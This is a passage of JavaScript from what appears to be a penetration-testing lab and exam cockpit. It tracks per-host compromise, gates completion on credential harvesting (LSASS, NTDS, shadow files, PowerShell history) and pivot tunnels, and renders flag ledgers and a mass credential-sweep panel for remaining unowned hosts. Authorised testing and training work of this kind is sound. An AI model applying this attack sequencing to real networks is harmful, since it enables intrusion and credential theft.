          if (uAdDom || !af || af.state !== 'supported' || !af.value) return;
          if (af.kind === 'ad.domain_known' || af.kind === 'host.domain') {
            var adn = String(af.value.domain || af.value.name || '').trim().toLowerCase().replace(/\.$/, '');
            if (adn.indexOf('.') > 0 && adn !== 'workgroup') uAdDom = adn;
          }
        });
      }
      if (!uAdDom && t && t.domain && String(t.domain).indexOf('.') > 0 && String(t.domain).toLowerCase() !== 'workgroup' && !uDs.isStandaloneMeta) {
        uAdDom = String(t.domain).trim().toLowerCase().replace(/\.$/, '');
      }
      var inSameAdScope = Boolean((uDs.hasAdMeta || uDs.isDcMeta || !!uAdDom) && (!tgtAdDom || !uAdDom || uAdDom === tgtAdDom));
      if ((tgtDs.hasAdMeta || isDcHarvestTarget) && !inSameAdScope && !inActivePivotScope) return false;
      return !(uf && uf.has && (uf.has('foothold.windows') || uf.has('foothold.linux') || uf.has('access.shell') || uf.has('access.admin') || uf.has('access.system') || uf.has('access.root') || uf.has('winrm.authenticated') || uf.has('ssh.authenticated') || (hostFacts.has('db.creds') && (uf.has('credential.validated') || uf.has('smb.authenticated')))));
    });
    var isWinCredHarvestHost = (hostFacts.has('ad.domain_known') || hostFacts.has('ad.dc_candidate') || hostFacts.has('host.multihomed'))
      && (hostFacts.has('foothold.windows') || hostFacts.has('access.system') || ((hostFacts.has('smb.reachable') || hostFacts.has('port:445') || hostFacts.has('os.windows'))
        && !hostFacts.has('foothold.linux') && !hostFacts.has('os.linux')));
    if (unresolved.length > 0 && anyUnresolvedLacksFoothold && isWinCredHarvestHost && (hostFacts.has('access.admin') || hostFacts.has('access.system'))) {
      if (!doneIds['dump-secrets']) {
        var hasLsassHarvest = hasHostScopedLsassDump(hostFacts, tgtKey, eng);
        var dumpActs = (OBOL.packs && OBOL.packs.actions) ? OBOL.packs.actions().filter(function (a) { return a.id === 'dump-secrets'; }) : [];
        var dumpSettled = dumpActs.length > 0 && dumpActs[0].settled && dumpActs[0].settled(hostFacts);
        var hasHostScopedHash = !!(tgtKey && Array.isArray(hostFacts.facts) && hostFacts.facts.some(function (f) {
          return f && f.state === 'supported' && f.scope === ('host:' + tgtKey) && (f.kind === 'hash.ntlm' || f.kind === 'credential.ntlm_hash');
        }));
        var hasBackupHiveHashes = hostFacts.has('privesc.backup_hives') && hasHostScopedHash;
        var credHarvestDone = hostFacts.has('loot.ntds') || hostFacts.has('db.creds') || dumpSettled || hasLsassHarvest || hasBackupHiveHashes;
        if (!credHarvestDone) return false;
      }
      var scopeUnownedIps = [];
      var hasActionablePeerOrDomainCred = hostFacts.has('loot.ntds')
        || (Array.isArray(eng && eng.facts) && eng.facts.some(function (f) { return f && f.state === 'supported' && f.kind === 'loot.ntds'; }));
      if (!hasActionablePeerOrDomainCred) {
        unresolved.forEach(function (t) {
          var uIp = t && (t.ip || t.id);
          if (!uIp || !OBOL.store || !OBOL.store.factSetForTarget) return;
          var uPrefix = uIp.split('.').slice(0, 3).join('.');
          if (isInternalPivotHost && uPrefix !== tgtPrefix) return;
          var uf = OBOL.store.factSetForTarget(uIp);
          var uDs = _hostDomainStatus(eng, uIp);
          var uExplicitStandalone = Boolean(
            (t && t.role === 'standalone') || uDs.isStandaloneMeta
            || (uf && uf.has && (uf.has('foothold.linux') || uf.has('os.linux')) && !uDs.hasAdMeta && !uDs.isDcMeta)
          );
          if (uExplicitStandalone) return;
          var pivRoute = (OBOL.store && typeof OBOL.store.pivotRouteForTarget === 'function') ? OBOL.store.pivotRouteForTarget(uIp) : null;
          var inRoutedSubScope = Boolean(
            (isInternalPivotHost && uPrefix === tgtPrefix)
            || (uPrefix !== tgtPrefix && tgtPivotPrefixes.indexOf(uPrefix) >= 0)
            || (pivRoute && pivRoute.pivotHost === tgtKey)
          );
          var uAdDom = '';
          if (uf && Array.isArray(uf.facts)) {
            uf.facts.forEach(function (af) {
              if (uAdDom || !af || af.state !== 'supported' || !af.value) return;
              if (af.kind === 'ad.domain_known' || af.kind === 'host.domain') {
                var adn = String(af.value.domain || af.value.name || '').trim().toLowerCase().replace(/\.$/, '');
                if (adn.indexOf('.') > 0 && adn !== 'workgroup') uAdDom = adn;
              }
            });
          }
          if (!uAdDom && t && t.domain && String(t.domain).indexOf('.') > 0 && String(t.domain).toLowerCase() !== 'workgroup' && !uDs.isStandaloneMeta) {
            uAdDom = String(t.domain).trim().toLowerCase().replace(/\.$/, '');
          }
          var inSameAd = Boolean((uDs.hasAdMeta || uDs.isDcMeta || !!uAdDom) && (!tgtAdDom || !uAdDom || uAdDom === tgtAdDom));
          if ((tgtDs.hasAdMeta || isDcHarvestTarget) && !inSameAd && !inRoutedSubScope) return;
          var hasFh = !!(uf && uf.has && (uf.has('foothold.windows') || uf.has('foothold.linux') || uf.has('access.shell') || uf.has('access.admin') || uf.has('access.system') || uf.has('access.root') || uf.has('winrm.authenticated') || uf.has('ssh.authenticated')));
          if (!hasFh) scopeUnownedIps.push(uIp);
        });
        if (scopeUnownedIps.length > 0) {
          var peerPoolCreds = _cachedCredentials(eng).filter(function (c) {
            if (!c || !c.user || (!c.password && !c.nthash)) return false;
            return !_isSkippedSweepCred(c, _normBareUser(c.user));
          });
          hasActionablePeerOrDomainCred = peerPoolCreds.some(function (c) {
            var ub = _normBareUser(c.user);
            return scopeUnownedIps.some(function (uIp) {
              var st = _hostCredStatus(eng, uIp, ub, c.id, c);
              if (!st || !st.needsSweep) return false;
              if (st.state === 'valid' && !c.forHost && c.originHost !== tgtKey) return false;
              return st.state === 'untested' || st.state === 'untested-local' || st.state === 'uac-admin' || (c.originHost === tgtKey && st.needsSweep);
            });
          });
        }
      }
      var postProofSweepDone = Boolean(
        doneIds['post-proof-loot-sweep']
        || hostFacts.has('privesc.ps_history')
        || (hostFacts.has('scan.local.interfaces') && hostFacts.has('scan.local.routes') && hostFacts.has('scan.local.neighbors'))
        || (Array.isArray(eng && eng.activities) && eng.activities.some(function (act) {
          if (!act) return false;
          var aTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
          if (aTgt && aTgt !== tgtKey) return false;
          var ok = (act.outcome && act.outcome.kind) || act.outcomeKind || '';
          if (ok === 'environment-error' || ok === 'parser-error' || ok === 'rejected' || ok === 'authorization-denied') return false;
          return (act.action_id || act.actionId) === 'post-proof-loot-sweep'
            || /ConsoleHost_history/i.test(String(act.command || act.dispatch || '') + '\n' + String(act.output || act.stdout || ''));
        }))
      );
      if (scopeUnownedIps.length > 0 && !hasActionablePeerOrDomainCred && !postProofSweepDone) return false;
    }
    var isLinuxHarvestHost = (hostFacts.has('foothold.linux') || hostFacts.has('os.linux')) && hostFacts.has('access.root') && hostFacts.has('host.multihomed');
    if (unresolved.length > 0 && isLinuxHarvestHost && !doneIds['linux-loot-hunt']) {
      var hasHarvestedSecretOnLinux = Array.isArray(hostFacts.facts) && hostFacts.facts.some(function (f) {
        return f && f.state === 'supported' && f.kind === 'credential.available' && f.value && (f.value.password || f.value.nthash || f.value.hash);
      });
      var linuxLootDone = hostFacts.has('loot.shadow') || hostFacts.has('credential.validated') || hostFacts.has('pivot.tunnel.active') || hasHarvestedSecretOnLinux;
      if (!linuxLootDone) return false;
    }
    var pivEstablished = _hasEstablishedPivotTunnel(eng, tgtKey) || (
      hostFacts.has('tunnel.socks')
      || (hostFacts.has('tunnel.route') && !(OBOL.pack && OBOL.pack.ligoloAwaitingKernelRoute && OBOL.pack.ligoloAwaitingKernelRoute(hostFacts, eng, tgtKey)))
    );
    if (hostFacts.has('host.multihomed') && !pivEstablished) {
      var hasZeroPortTarget = tgts.length > 1 && tgts.some(function (t) {
        var oIp = t && (t.ip || t.id);
        return oIp && oIp !== tgtKey && _hostOpenPorts(eng, oIp).length === 0;
      });
      if (hasZeroPortTarget) return false;
    }
    return true;
  }

  function _buildPerHostFlagLedger(eng, tgts, slotMeta) {
    var rows = [];
    var copyLines = [];
    tgts.forEach(function (t) {
      var ip = (t && (t.ip || t.id)) || '';
      if (!ip) return;
      var tf = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(ip) : null;
      var hostname = _resolveHostTitle(t, ip, tf);
      var slots = _extractSlotDetails(tf);
      var ipLow = ip.toLowerCase();
      var hostLow = hostname ? hostname.toLowerCase() : '';
      var inAdSet = slotMeta.adSet.indexOf(ipLow) >= 0 || (hostLow && slotMeta.adSet.indexOf(hostLow) >= 0);
      var isDc = !!(tf && tf.has && tf.has('ad.dc_candidate'));
      var isAdMember = !isDc && (inAdSet || !!(tf && tf.has && tf.has('ad.domain_known') && (tf.has('foothold.windows') || tf.has('os.windows') || tf.has('smb.reachable'))));
      var badge = isDc ? 'DC' : (isAdMember ? 'AD' : '');
      var proofOk = (!slots.rawLocal || slots.localOnHost) && (!slots.rawRoot || slots.rootOnHost);
      rows.push({
        ip: ip,
        hostname: hostname,
        badge: badge,
        localFlag: slots.rawLocal,
        localSwept: slots.localSwept,
        localOnHost: slots.localOnHost,
        rootFlag: slots.rawRoot,
        rootSwept: slots.rootSwept,
        rootOnHost: slots.rootOnHost,
        proofOk: proofOk
      });
      var hdr = hostname ? (ip + ' (' + hostname + ')') : ip;
      copyLines.push(hdr);
      copyLines.push(slotMeta.localLabel + ': ' + (slots.rawLocal || (slots.localSwept ? 'N/A (swept)' : 'pending')));
      copyLines.push(slotMeta.rootLabel + ': ' + (slots.rawRoot || (slots.rootSwept ? 'N/A (swept)' : 'pending')));
      copyLines.push('');
    });
    return {
      rows: rows,
      copyAllText: copyLines.join('\n').trim()
    };
  }

  function evaluateCompletionState(eng, activeTarget, facts, flagsOn) {
    if (!flagsOn || !facts || !facts.has) return { complete: false };
    var tgts = (eng && eng.targets) || [];
    var isMultiHost = tgts.length > 1;
    var slotMeta = _resolveFlagSlotLabels(eng);
    var engagementLabel = (eng && (eng.name || eng.title)) || (isMultiHost ? (tgts.length + ' Targets') : 'Engagement');

    // Overview ("All Targets") mode on multi-host engagements: require every target in scope to be resolved
    // rather than falling back to eng.params.target and mixing another host's factSet.
    if (!activeTarget && isMultiHost && OBOL.store && OBOL.store.factSetForTarget) {
      var overviewUnresolved = [];
      tgts.forEach(function (t) {
        var ip = t && (t.ip || t.id);
        if (!ip) return;
        var tf = OBOL.store.factSetForTarget(ip);
        var tDone = tf && tf.has && (tf.has('objective.root_flag') || tf.has('host.system_flag_sweep_complete') || tf.has('host.root_flag_sweep_complete'));
        if (!tDone) overviewUnresolved.push(t);
      });
      if (overviewUnresolved.length > 0) return { complete: false };
      var everyHostComplete = tgts.every(function (t) {
        var ip = t && (t.ip || t.id);
        if (!ip) return true;
        var tf = OBOL.store.factSetForTarget(ip);
        return _isSingleTargetComplete(eng, ip, tf, tgts, []);
      });
      if (!everyHostComplete) return { complete: false };
      var ovLedger = _buildPerHostFlagLedger(eng, tgts, slotMeta);
      return {
        complete: true,
        allTargetsComplete: true,
        isMultiHost: true,
        isOverview: true,
        focusedTarget: null,
        targetCount: ovLedger.rows.length,
        engagementLabel: engagementLabel,
        unresolvedTargets: [],
        localLabel: slotMeta.localLabel,
        rootLabel: slotMeta.rootLabel,
        proofRequired: slotMeta.proofRequired,
        perHostFlags: ovLedger.rows,
        copyAllText: ovLedger.copyAllText,
        rootFlag: '',
        localFlag: '',
        targetLabel: engagementLabel
      };
    }

    var tgtKey = activeTarget || (eng && eng.params && eng.params.target) || (tgts[0] && (tgts[0].ip || tgts[0].id)) || '';
    var hostFacts = facts;
    if (tgtKey && OBOL.store && typeof OBOL.store.factSetForTarget === 'function') {
      var scopedFs = OBOL.store.factSetForTarget(tgtKey);
      if (scopedFs && Array.isArray(scopedFs.facts) && scopedFs.facts.length > 0) {
        hostFacts = scopedFs;
      }
    }

    var unresolved = [];
    if (isMultiHost && OBOL.store && OBOL.store.factSetForTarget) {
      tgts.forEach(function (t) {
        var ip = t && (t.ip || t.id);
        if (!ip || ip === tgtKey) return;
        var tf = OBOL.store.factSetForTarget(ip);
        var tDone = tf && tf.has && (tf.has('objective.root_flag') || tf.has('host.system_flag_sweep_complete') || tf.has('host.root_flag_sweep_complete'));
        if (!tDone) unresolved.push(t);
      });
    }

    if (!_isSingleTargetComplete(eng, tgtKey, hostFacts, tgts, unresolved)) {
      return { complete: false };
    }

    var slots = _extractSlotDetails(hostFacts);
    var allDone = unresolved.length === 0;
    var ledger = (isMultiHost && allDone && OBOL.store && OBOL.store.factSetForTarget)
      ? _buildPerHostFlagLedger(eng, tgts, slotMeta)
      : { rows: [], copyAllText: '' };

    return {
      complete: true,
      allTargetsComplete: allDone,
      isMultiHost: isMultiHost,
      isOverview: false,
      focusedTarget: isMultiHost ? tgtKey : null,
      targetCount: ledger.rows.length || tgts.length || 1,
      engagementLabel: engagementLabel,
      unresolvedTargets: unresolved,
      localLabel: slotMeta.localLabel,
      rootLabel: slotMeta.rootLabel,
      proofRequired: slotMeta.proofRequired,
      perHostFlags: ledger.rows,
      copyAllText: ledger.copyAllText,
      rootFlag: slots.rootDisplay,
      localFlag: slots.localDisplay,
      rawRootFlag: slots.rawRoot,
      rawLocalFlag: slots.rawLocal,
      targetLabel: tgtKey || 'this target'
    };
  }

  function renderCompletionBanner(comp, onFlowCount) {
    if (!comp || !comp.complete) return '';
    var localLabel = comp.localLabel || 'user.txt';
    var rootLabel = comp.rootLabel || 'root.txt';

    if (comp.allTargetsComplete && comp.isMultiHost && Array.isArray(comp.perHostFlags) && comp.perHostFlags.length > 0) {
      var ledgerRowsHtml = comp.perHostFlags.map(function (row) {
        var isFocused = !!(comp.focusedTarget && comp.focusedTarget === row.ip);
        var hostCell = row.hostname
          ? ('<span class="ns-ledger-host">' + esc(row.hostname) + '</span>')
          : '<span class="ns-ledger-empty">-</span>';
        if (row.badge) {
          hostCell += ' <span class="ns-ledger-badge ns-ledger-badge-' + esc(row.badge.toLowerCase()) + '">' + esc(row.badge) + '</span>';
        }
        var localCell = row.localFlag
          ? ('<div class="ns-ledger-flag-cell"><code class="ns-flag-v">' + esc(row.localFlag) + '</code>'
            + '<button type="button" class="btn-copy ns-flag-copy" data-copy="' + U.attr(row.localFlag) + '" data-copy-toast="Flag copied">copy</button></div>')
          : (row.localSwept
            ? '<span class="ns-ledger-swept" title="No ' + U.attr(localLabel) + ' present on this host (sweep verified)">N/A - Swept</span>'
            : '<span class="ns-ledger-empty">-</span>');
        var rootCell = row.rootFlag
          ? ('<div class="ns-ledger-flag-cell"><code class="ns-flag-v">' + esc(row.rootFlag) + '</code>'
            + '<button type="button" class="btn-copy ns-flag-copy" data-copy="' + U.attr(row.rootFlag) + '" data-copy-toast="Flag copied">copy</button></div>')
          : (row.rootSwept
            ? '<span class="ns-ledger-swept" title="System/Admin compromise verified (sweep complete)">N/A - Swept</span>'
            : '<span class="ns-ledger-empty">-</span>');
        var proofCol = '';
        if (comp.proofRequired) {
          var hasAnyHash = !!(row.localFlag || row.rootFlag);
          proofCol = '<td class="ns-ledger-col-proof">'
            + (!hasAnyHash
              ? '<span class="ns-proof-badge swept">Swept</span>'
              : (row.proofOk
                ? '<span class="ns-proof-badge ok" title="Interactive on-host output recorded">On-Host ✓</span>'
                : '<span class="ns-proof-badge warn" title="Confirm interactive screenshot with flag + ipconfig/ip a + whoami">Check Proof</span>'))
            + '</td>';
        }
        return '<tr class="ns-ledger-row' + (isFocused ? ' is-focused' : '') + '">'
          + '<td class="ns-ledger-col-ip"><button type="button" class="btn-target-pill ns-ledger-ip-btn" data-tid="' + U.attr(row.ip) + '" title="Focus ' + U.attr(row.ip) + ' in Cockpit">' + esc(row.ip) + '</button></td>'
          + '<td class="ns-ledger-col-host">' + hostCell + '</td>'
          + '<td class="ns-ledger-col-flag">' + localCell + '</td>'
          + '<td class="ns-ledger-col-flag">' + rootCell + '</td>'
          + proofCol
          + '</tr>';
      }).join('');

      var h2Text = comp.focusedTarget
        ? ('Congratulations! All ' + comp.targetCount + ' targets resolved across ' + esc(comp.engagementLabel) + ' (viewing ' + esc(comp.focusedTarget) + ').')
        : ('Congratulations! All flags captured across ' + esc(comp.engagementLabel) + ' (' + comp.targetCount + ' / ' + comp.targetCount + ' targets).');

      return '<div class="ns-complete-banner ns-complete-multi" role="region" aria-label="Objective Complete">'
        + '<div class="ns-complete-head">'
        + '<span class="ns-complete-icon" aria-hidden="true">' + (OBOL.ic ? OBOL.ic('flag') : '') + '</span>'
        + '<div class="ns-complete-titles">'
        + '<div class="ns-complete-kicker">Objective Complete · All Targets Resolved (' + comp.targetCount + ' / ' + comp.targetCount + ')</div>'
        + '<h2 class="ns-complete-h2">' + h2Text + '</h2>'
        + '<p class="ns-complete-p">Every in-scope host is resolved and its flags, credentials, and attack chain are recorded per target below. Export your exam/lab report now, copy all flags at once, or click any host IP to inspect optional post-exploitation moves.</p>'
        + '</div>'
        + '</div>'
        + '<div class="ns-complete-ledger-wrap">'
        + '<table class="ns-complete-ledger">'
        + '<thead><tr>'
        + '<th>Target IP</th>'
        + '<th>Hostname</th>'
        + '<th>' + esc(localLabel) + '</th>'
        + '<th>' + esc(rootLabel) + '</th>'
        + (comp.proofRequired ? '<th>Proof</th>' : '')
        + '</tr></thead>'
        + '<tbody>' + ledgerRowsHtml + '</tbody>'
        + '</table>'
        + '</div>'
        + '<div class="ns-complete-actions">'
        + '<a href="#/report" class="btn-primary ns-complete-btn">View &amp; Export Report →</a>'
        + (comp.copyAllText ? '<button type="button" class="btn-ghost btn-copy ns-complete-btn" data-copy="' + U.attr(comp.copyAllText) + '" data-copy-toast="All flags copied">Copy All Flags</button>' : '')
        + '<a href="#/findings" class="btn-ghost ns-complete-btn">Review Findings</a>'
        + '<a href="#/scoreboard" class="btn-ghost ns-complete-btn">Scoreboard &amp; Flags</a>'
        + '<a href="#/targets" class="btn-ghost ns-complete-btn">Manage Targets</a>'
        + '</div>'
        + '</div>';
    }

    var flagsHtml = '<div class="ns-complete-flags">';
    if (comp.localFlag) {
      var canCopyLocal = !!(comp.rawLocalFlag || !/^Verified N\/A/i.test(comp.localFlag));
      flagsHtml += '<div class="ns-complete-flag-pill">'
        + '<span class="ns-flag-k">' + esc(localLabel) + '</span>'
        + '<code class="ns-flag-v">' + esc(comp.localFlag) + '</code>'
        + (canCopyLocal ? '<button type="button" class="btn-copy ns-flag-copy" data-copy="' + U.attr(comp.rawLocalFlag || comp.localFlag) + '" data-copy-toast="Flag copied">copy</button>' : '')
        + '</div>';
    }
    if (comp.rootFlag) {
      var canCopyRoot = !!(comp.rawRootFlag || !/^Verified N\/A/i.test(comp.rootFlag));
      flagsHtml += '<div class="ns-complete-flag-pill ns-complete-flag-root">'
        + '<span class="ns-flag-k">' + esc(rootLabel) + '</span>'
        + '<code class="ns-flag-v">' + esc(comp.rootFlag) + '</code>'
        + (canCopyRoot ? '<button type="button" class="btn-copy ns-flag-copy" data-copy="' + U.attr(comp.rawRootFlag || comp.rootFlag) + '" data-copy-toast="Flag copied">copy</button>' : '')
        + '</div>';
    }
    flagsHtml += '</div>';

    if (comp.allTargetsComplete) {
      return '<div class="ns-complete-banner" role="region" aria-label="Objective Complete">'
        + '<div class="ns-complete-head">'
        + '<span class="ns-complete-icon" aria-hidden="true">' + (OBOL.ic ? OBOL.ic('flag') : '') + '</span>'
        + '<div class="ns-complete-titles">'
        + '<div class="ns-complete-kicker">Objective Complete · All Targets Resolved</div>'
        + '<h2 class="ns-complete-h2">Congratulations! All flags have been captured on ' + esc(comp.targetLabel) + '.</h2>'
        + '<p class="ns-complete-p">Your attack chain, credentials, findings, and proof flags are recorded. You can export your exam/lab report now, or expand the optional drawer below if you want to practice post-exploitation and persistence techniques.</p>'
        + '</div>'
        + '</div>'
        + flagsHtml
        + '<div class="ns-complete-actions">'
        + '<a href="#/report" class="btn-primary ns-complete-btn">View &amp; Export Report →</a>'
        + '<a href="#/findings" class="btn-ghost ns-complete-btn">Review Findings</a>'
        + '<a href="#/scoreboard" class="btn-ghost ns-complete-btn">Scoreboard &amp; Flags</a>'
        + '<a href="#/targets" class="btn-ghost ns-complete-btn">Manage Targets</a>'
        + '</div>'
        + '</div>';
    }

    var nextBtns = comp.unresolvedTargets.map(function (t) {
      var ip = t.ip || t.id;
      var label = t.hostname ? (ip + ' (' + t.hostname + ')') : ip;
      return '<button type="button" class="btn-primary btn-target-pill ns-complete-btn" data-tid="' + U.attr(ip) + '">Switch to ' + esc(label) + ' →</button>';
    }).join('');

    var massSweepBannerHtml = '';
    var bannerMassSweep = computeMassCredSweep(OBOL.store && OBOL.store.active && OBOL.store.active());
    if (bannerMassSweep && bannerMassSweep.creds.length > 0 && (bannerMassSweep.command || bannerMassSweep.lockoutSafeMode)) {
      var credNames = bannerMassSweep.creds.map(function (mc) {
        return mc.user + ' (' + mc.type + (mc.forHost ? ' → ' + mc.forHost : '') + ')';
      }).join(', ');
      var bannerLockoutPill = bannerMassSweep.lockoutSafeMode
        ? ('<span class="ns-lockout-pill" style="display:inline-flex;align-items:center;margin-left:8px;padding:2px 8px;border-radius:999px;font-size:11px;font-weight:700;background:rgba(210,153,34,0.18);border:1px solid rgba(210,153,34,0.55);color:#e3b341">'
          + esc('Lockout Threshold: ' + bannerMassSweep.lockoutThreshold + ' - Safe SMB-First Mode')
          + '</span>')
        : '';
      var bannerPassPolBtn = (bannerMassSweep.canAutoPassPol && bannerMassSweep.passPolCommand)
        ? ('<button type="button" class="btn-ghost ns-complete-btn btn-copy" data-copy="' + U.attr(bannerMassSweep.passPolCommand) + '" data-target-ip="' + U.attr(bannerMassSweep.targetIps[0] || '') + '">Copy + --pass-pol</button>')
        : '';
      var bannerQuickHtml = bannerMassSweep.command
        ? ('<div style="display:flex;gap:6px;flex-wrap:wrap">'
          + '<button type="button" class="btn-primary ns-complete-btn btn-copy" data-copy="' + U.attr(bannerMassSweep.command) + '" data-target-ip="' + U.attr(bannerMassSweep.targetIps[0] || '') + '">Copy Batch Sweep (' + bannerMassSweep.creds.length + ' Creds)</button>'
          + bannerPassPolBtn
          + '<button type="button" class="btn-ghost ns-complete-btn" data-mass-sweep-paste="1" data-cmd="' + U.attr(bannerMassSweep.command) + '" data-target-ip="' + U.attr(bannerMassSweep.targetIps[0] || '') + '">Paste Sweep Output</button>'
          + '</div>')
        : '';
      var bannerPauseNote = (bannerMassSweep.lockoutPausedCreds && bannerMassSweep.lockoutPausedCreds.length)
        ? ('<div class="ns-lockout-pause-note" style="font-size:11.5px;margin-bottom:6px;color:#e3b341">Domain probes paused to prevent lockout at threshold ' + esc(String(bannerMassSweep.lockoutThreshold)) + ' for: ' + esc(bannerMassSweep.lockoutPausedCreds.join(', ')) + '</div>')
        : '';
      var bannerPreHtml = bannerMassSweep.command
        ? ('<pre class="cmd-run" style="margin:0;padding:6px 8px;font-size:11.5px"><code>' + esc(bannerMassSweep.command) + '</code></pre>')
        : '';
      massSweepBannerHtml = '<div class="ns-mass-sweep-banner" data-sweep-targets="' + U.attr(bannerMassSweep.targetIps.join(',')) + '" style="margin:12px 0;padding:10px 12px;border-radius:8px;background:rgba(16,185,129,0.08);border:1px solid rgba(16,185,129,0.28)">'
        + '<div style="display:flex;align-items:center;justify-content:space-between;gap:8px;flex-wrap:wrap;margin-bottom:6px">'
        + '<div><strong>Mass-Test ' + bannerMassSweep.creds.length + ' Untested Credential' + (bannerMassSweep.creds.length === 1 ? '' : 's') + ' on Remaining Unowned Hosts (' + esc(bannerMassSweep.targetIps.join(', ')) + ')</strong>'
        + bannerLockoutPill
        + '<div style="font-size:12px;opacity:0.85;margin-top:2px">Accounts queued: ' + esc(credNames) + '</div></div>'
        + bannerQuickHtml
        + '</div>'
        + bannerPauseNote
        + bannerPreHtml
        + '</div>';
    }

    return '<div class="ns-complete-banner ns-host-complete-banner" role="region" aria-label="Host Complete">'
      + '<div class="ns-complete-head">'
      + '<span class="ns-complete-icon" aria-hidden="true">' + (OBOL.ic ? OBOL.ic('flag') : '') + '</span>'
      + '<div class="ns-complete-titles">'
      + '<div class="ns-complete-kicker">Host Complete · ' + comp.unresolvedTargets.length + ' Unresolved Target' + (comp.unresolvedTargets.length === 1 ? '' : 's') + ' Remaining</div>'
      + '<h2 class="ns-complete-h2">All flags captured on ' + esc(comp.targetLabel) + '!</h2>'
      + '<p class="ns-complete-p">This host is fully compromised. Mass-test your newly harvested credentials against the remaining unowned hosts below, or switch focus to continue.</p>'
      + '</div>'
      + '</div>'
      + flagsHtml
      + massSweepBannerHtml
      + '<div class="ns-complete-actions">'
      + nextBtns
      + '<a href="#/targets" class="btn-ghost ns-complete-btn">View All Targets</a>'
      + '<a href="#/report" class="btn-ghost ns-complete-btn">Preview Report</a>'
      + '</div>'
      + '</div>';
  }

  var _deckActiveStepId = null;

  function renderHeroOperatorDeck(facts, params, eng) {
    eng = eng || (OBOL.store && OBOL.store.active && OBOL.store.active()) || {};
    var deck = (OBOL.pathChooser && typeof OBOL.pathChooser.buildDeck === 'function')
      ? OBOL.pathChooser.buildDeck(facts, params, eng)
      : null;
    if (!deck) return '';
    var deckOpen = !!(eng && eng.ui && eng.ui.operatorDeckOpen);
    var tabs = deck.tabs || [];
    var savedTabId = (eng && eng.ui && (eng.ui.operatorDeckTab || eng.ui.deckTab)) || '';
    var selTab = (savedTabId && tabs.filter(function (t) { return t.id === savedTabId; })[0])
      || deck.selectedTab
      || tabs[0]
      || null;
    var activeTabId = selTab ? selTab.id : 'flags';
    var lanes = (selTab && selTab.lanes) || [];
    var savedLaneMap = (eng && eng.ui && eng.ui.operatorDeckLane) || {};
    var savedLaneId = selTab ? savedLaneMap[selTab.id] : '';
    var selLane = (savedLaneId && lanes.filter(function (l) { return l.id === savedLaneId; })[0])
      || ((deck.selectedLane && lanes.indexOf(deck.selectedLane) >= 0) ? deck.selectedLane : null)
      || lanes.filter(function (l) { return l.status === 'ready'; })[0]
      || lanes[0]
      || null;

    var credList = (OBOL.credbar && typeof OBOL.credbar.list === 'function')
      ? OBOL.credbar.list(eng)
      : ((OBOL.creds && typeof OBOL.creds.gather === 'function')
          ? OBOL.creds.gather(eng, facts)
          : ((OBOL.context && typeof OBOL.context.credentials === 'function')
              ? OBOL.context.credentials(eng)
              : []));
    var explicitActiveTarget = (OBOL.store && typeof OBOL.store.activeTarget === 'function') ? (OBOL.store.activeTarget() || '') : '';
    var deckTarget = (deck && deck.target) || explicitActiveTarget || (params && params.target) || '';
    var activeCredKey = (OBOL.context && typeof OBOL.context.selectedId === 'function' && deckTarget)
      ? (OBOL.context.selectedId(eng, deckTarget) || '')
      : ((OBOL.creds && typeof OBOL.creds.activeKey === 'function' && explicitActiveTarget) ? OBOL.creds.activeKey(eng) : '');
    var effectiveCredId = activeCredKey || ((!explicitActiveTarget && params && params.target && deckTarget && params.target !== deckTarget) ? '' : ((params && params.credentialId) || ''));
    var paramsMatchDeckTarget = !!(params && (!params.target || !deckTarget || params.target === deckTarget));
    var targetParamPw = paramsMatchDeckTarget ? String((params && params.password) || '') : '';
    var targetParamNt = paramsMatchDeckTarget ? String((params && params.nthash) || '').toLowerCase() : '';
    var targetParamUser = paramsMatchDeckTarget ? String((params && (params.username || params.user)) || '').toLowerCase() : '';
    var targetParamDom = paramsMatchDeckTarget ? String((params && (params.authRealm || params.auth_realm || params.domain)) || '').toLowerCase() : '';
    var hasActiveCred = !!(effectiveCredId || targetParamUser);
    var actId = deck.activeIdentity || {};
    var selectedDeckIdx = -1;
    if (hasActiveCred && credList.length) {
      if (effectiveCredId) {
        for (var di0 = 0; di0 < credList.length; di0++) {
          var dc0 = credList[di0] || {};
          var dcid0 = dc0.id || (OBOL.creds && OBOL.creds.keyOf ? OBOL.creds.keyOf(dc0) : (dc0.user || dc0.username || ''));
          var dcKey0 = (OBOL.creds && OBOL.creds.keyOf) ? OBOL.creds.keyOf(dc0) : dcid0;
          if (dcid0 === effectiveCredId || dcKey0 === effectiveCredId || (Array.isArray(dc0.altIds) && dc0.altIds.indexOf(effectiveCredId) >= 0)) {
            selectedDeckIdx = di0;
            break;
          }
        }
      }
      if (selectedDeckIdx < 0 && targetParamUser) {
        for (var di1 = 0; di1 < credList.length; di1++) {
          var dc1 = credList[di1] || {};
          if (String(dc1.user || dc1.username || '').toLowerCase() !== targetParamUser) continue;
          var dcPw1 = String(dc1.secret || dc1.password || '');
          var dcNt1 = String(dc1.nthash || '').toLowerCase();
          var dcDom1 = String(dc1.domain || '').toLowerCase();
          if (targetParamDom && dcDom1 && dcDom1 !== targetParamDom) continue;
          if (targetParamPw) {
            if (dcPw1 === targetParamPw) { selectedDeckIdx = di1; break; }
            if (dc1.type === 'PW' || dcPw1) { if (selectedDeckIdx < 0) selectedDeckIdx = di1; }
          } else if (targetParamNt) {
            if (dcNt1 === targetParamNt) { selectedDeckIdx = di1; break; }
            if (dc1.type === 'NT' || (dcNt1 && !dcPw1)) { if (selectedDeckIdx < 0) selectedDeckIdx = di1; }
          } else {
            selectedDeckIdx = di1;
            break;
          }
        }
      }
      if (selectedDeckIdx < 0 && targetParamUser) {
        for (var di2 = 0; di2 < credList.length; di2++) {
          var dc2 = credList[di2] || {};
          if (String(dc2.user || dc2.username || '').toLowerCase() === targetParamUser) {
            selectedDeckIdx = di2;
            break;
          }
        }
      }
    }

    // Single inline Identity selector in the top bar (zero extra rows)
    var idSelectHtml = '<label class="hero-op-id-select-wrap' + (hasActiveCred ? (actId.isAdmin ? ' is-admin' : ' is-user') : ' is-anon') + '" title="Switch active identity for Operator Deck commands">'
      + '<span class="hero-op-id-ic">' + OBOL.ic(actId.isAdmin ? 'shield' : 'key') + '</span>'
      + '<select class="hero-op-cred-select" data-deck-cred-select aria-label="Active Identity">'
      + '<option value="none"' + (!hasActiveCred || selectedDeckIdx < 0 ? ' selected' : '') + '>Null / No Credential</option>'
      + credList.map(function (c, cIdx) {
